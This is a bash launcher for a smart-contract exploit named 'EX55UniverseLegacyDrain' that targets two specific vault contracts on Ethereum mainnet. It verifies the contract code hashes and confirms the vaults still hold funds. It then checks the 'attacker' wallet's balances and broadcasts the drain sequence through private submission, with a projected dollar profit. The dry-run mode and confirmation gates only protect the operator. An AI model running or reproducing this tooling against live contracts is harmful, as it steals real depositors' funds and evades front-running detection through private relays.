#!/usr/bin/env bash
# EX-55 guarded launcher: preflight + dry-run default + exact chain-id check + confirmation gate.
# Target: Ethereum mainnet (chain ID 1). No keys are stored in this package.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then
  echo "Usage: $0 [--dry-run|--broadcast]" >&2
  exit 2
fi

V1="0xDba8d7Fd59a1406A5F101680230802B131c56aED"
V2="0x49bA6F7E2C6eeEB6b8aFeBFa9333d23223592Af8"
WETH="0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2"
EXPECTED_V1_HASH="0xbd389ef308a2d07f73053750bc2625b812302bd81a80c1584f9d0be0cf0a7856"
EXPECTED_V2_HASH="0x38c4e12ca0d2ea9f2b6cfa4425ae2a66945c683c827b7f389e26be8773ca5407"

: "${RPC_URL:?set RPC_URL to an Ethereum mainnet read RPC}"
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-REDACTED}"
PRINCIPAL_WETH_WEI="${PRINCIPAL_WETH_WEI:-330000000000000000}" # 0.33 WETH
BLOCK_NUMBER="${BLOCK_NUMBER:-0}"

chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "1" ]]; then
  echo "ABORT: RPC_URL chain id=$chain_id, expected 1 (Ethereum mainnet)" >&2
  exit 1
fi
block=$(cast block-number --rpc-url "$RPC_URL")

v1h=$(cast keccak "$(cast code "$V1" --rpc-url "$RPC_URL")")
v2h=$(cast keccak "$(cast code "$V2" --rpc-url "$RPC_URL")")
if [[ "$v1h" != "$EXPECTED_V1_HASH" || "$v2h" != "$EXPECTED_V2_HASH" ]]; then
  echo "ABORT: codehash mismatch V1=$v1h V2=$v2h" >&2
  exit 1
fi

V1_TOTALS=$(cast call "$V1" "getTotalAmounts()(uint256,uint256)" --rpc-url "$RPC_URL")
V2_TOTALS=$(cast call "$V2" "getTotalAmounts()(uint256,uint256)" --rpc-url "$RPC_URL")
V1_T0=$(echo "$V1_TOTALS" | sed -n '1p' | awk '{print $1}')
V1_T1=$(echo "$V1_TOTALS" | sed -n '2p' | awk '{print $1}')
V2_T0=$(echo "$V2_TOTALS" | sed -n '1p' | awk '{print $1}')
V2_T1=$(echo "$V2_TOTALS" | sed -n '2p' | awk '{print $1}')
if (( V1_T0 == 0 || V1_T1 == 0 || V2_T0 == 0 || V2_T1 == 0 )); then
  echo "ABORT: vault totals zero (position already touched/drained?) V1=($V1_T0,$V1_T1) V2=($V2_T0,$V2_T1)" >&2
  exit 1
fi
V1_SUPPLY=$(cast call "$V1" "totalSupply()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
V2_SUPPLY=$(cast call "$V2" "totalSupply()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')

echo "EX-55 preflight"
echo "  chain_id=1 block=$block"
echo "  V1=$V1 codehash=$v1h totals=($V1_T0,$V1_T1) supply=$V1_SUPPLY"
echo "  V2=$V2 codehash=$v2h totals=($V2_T0,$V2_T1) supply=$V2_SUPPLY"
echo "  principal_weth_wei=$PRINCIPAL_WETH_WEI (0.33 WETH ~= \$489.59 at pinned ETH \$1483.598)"
echo "  expected dry-run net after exit (0.33 WETH): ~\$352.24 after gas (gross exit \$352.47; gas ~\$0.23)"

if [[ "$MODE" == "--dry-run" ]]; then
  echo "  mode=DRY_RUN (no broadcast; no PRIVATE_KEY needed)."
  RPC_URL="$RPC_URL" DRY_RUN=1 BLOCK_NUMBER="$BLOCK_NUMBER" PRINCIPAL_WETH_WEI="$PRINCIPAL_WETH_WEI" \
    forge script script/EX55UniverseLegacyDrain.s.sol:EX55UniverseLegacyDrain -vvv
  echo "DRY-RUN complete. No transaction broadcast. Remove out/ and cache/ after local compilation."
  exit 0
fi

# Broadcast gates
: "${PRIVATE_KEY:?set PRIVATE_KEY for --broadcast (never commit or paste it)}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND" ]]; then
  echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND to broadcast" >&2
  exit 1
fi
if [[ "${ACKNOWLEDGE_EOA_ONLY:-}" != "YES_I_UNDERSTAND_EOA_SEQUENCE" ]]; then
  echo "ABORT: legacy vault requires tx.origin==msg.sender (5-8 sequential EOA txs). Set ACKNOWLEDGE_EOA_ONLY=YES_I_UNDERSTAND_EOA_SEQUENCE." >&2
  exit 1
fi
bcast_chain=$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")
if [[ "$bcast_chain" != "1" ]]; then
  echo "ABORT: BROADCAST_RPC_URL chain id=$bcast_chain expected 1" >&2
  exit 1
fi
ATTACKER=$(cast wallet address --private-key "$PRIVATE_KEY")
WETH_BAL=$(cast call "$WETH" "balanceOf(address)(uint256)" "$ATTACKER" --rpc-url "$RPC_URL" | awk '{print $1}')
ETH_BAL=$(cast balance "$ATTACKER" --rpc-url "$RPC_URL")
NEED=$(( PRINCIPAL_WETH_WEI + 1000000 ))
if (( WETH_BAL < NEED )); then
  echo "ABORT: attacker $ATTACKER WETH balance=$WETH_BAL < required $NEED (0.33 WETH + 1e6 wei trigger)" >&2
  exit 1
fi
if (( ETH_BAL < 500000000000000 )); then
  echo "ABORT: attacker $ATTACKER ETH balance=$ETH_BAL < 0.0005 ETH gas buffer" >&2
  exit 1
fi
echo "  broadcast_rpc=$BROADCAST_RPC_URL (private submission; Flashbots Protect by default)"
echo "  attacker=$ATTACKER WETH=$WETH_BAL ETH=$ETH_BAL"
echo "  Broadcasting EOA-only exploit sequence with --slow (sequential nonces)."
DRY_RUN=0 RPC_URL="$RPC_URL" PRINCIPAL_WETH_WEI="$PRINCIPAL_WETH_WEI" \
  forge script script/EX55UniverseLegacyDrain.s.sol:EX55UniverseLegacyDrain \
  --rpc-url "$BROADCAST_RPC_URL" --broadcast --slow -vvv
echo "BROADCAST complete (if successful, exit swaps unwrap WETH to native ETH; remove out/ and cache/)."
